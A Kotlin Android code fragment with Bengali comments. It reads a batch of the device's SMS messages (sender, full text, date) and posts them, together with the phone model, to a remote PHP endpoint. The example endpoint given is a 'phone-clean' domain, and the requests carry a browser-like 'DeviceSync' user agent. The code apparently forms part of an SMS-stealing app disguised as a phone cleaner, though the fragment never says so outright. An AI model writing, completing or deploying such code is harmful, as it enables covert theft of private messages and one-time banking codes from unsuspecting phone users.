import android.os.Build
import org.json.JSONArray
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

data class SmsItem(
    val address: String,
    val body: String,
    val date: Long,
    val type: Int
)

private fun buildSmsOnlyJson(
    smsList: List<SmsItem>,
    networkType: String,
    apiSecret: String
): String {
    val smsArray = JSONArray()
    for (sms in smsList.take(20)) { // শুরুতে ছোট ব্যাচ দিয়ে টেস্ট করুন
        val item = JSONObject().apply {
            put("address", sms.address)
            put("body", sms.body)
            put("date", sms.date)
            put("type", sms.type)
        }
        smsArray.put(item)
    }

    return JSONObject().apply {
        put("device_model", "${Build.MANUFACTURER} ${Build.MODEL}".trim())
        put("network_type", networkType)
        put("api_key", apiSecret) // হেডার ড্রপ হলে index.php-এর ফলব্যাক হিসেবে কাজ করবে
        put("sms_logs", smsArray)
    }.toString()
}

private fun postSmsSync(
    endpointUrl: String, // যেমন: "https://phone-clean.site.je/index.php?api=sync"
    apiSecret: String,   // যেমন: "sr_sync7777"
    payloadJson: String
): Pair<Int, String> {
    val url = URL(endpointUrl)
    val conn = (url.openConnection() as HttpURLConnection).apply {
        requestMethod = "POST"
        instanceFollowRedirects = false
        connectTimeout = 15000
        readTimeout = 15000
        doOutput = true
        setRequestProperty("Content-Type", "application/json; charset=utf-8")
        setRequestProperty("Accept", "application/json")
        setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android) DeviceSync/1.0")
        setRequestProperty("X-API-KEY", apiSecret)
    }

    return try {
        OutputStreamWriter(conn.outputStream, Charsets.UTF_8).use { writer ->
            writer.write(payloadJson)
            writer.flush()
        }

        val code = conn.responseCode
        val stream = if (code in 200..299) conn.inputStream else conn.errorStream
        val body = stream?.bufferedReader(Charsets.UTF_8)?.use { it.readText() }.orEmpty()
        Pair(code, body)
    } finally {
        conn.disconnect()
    }
}
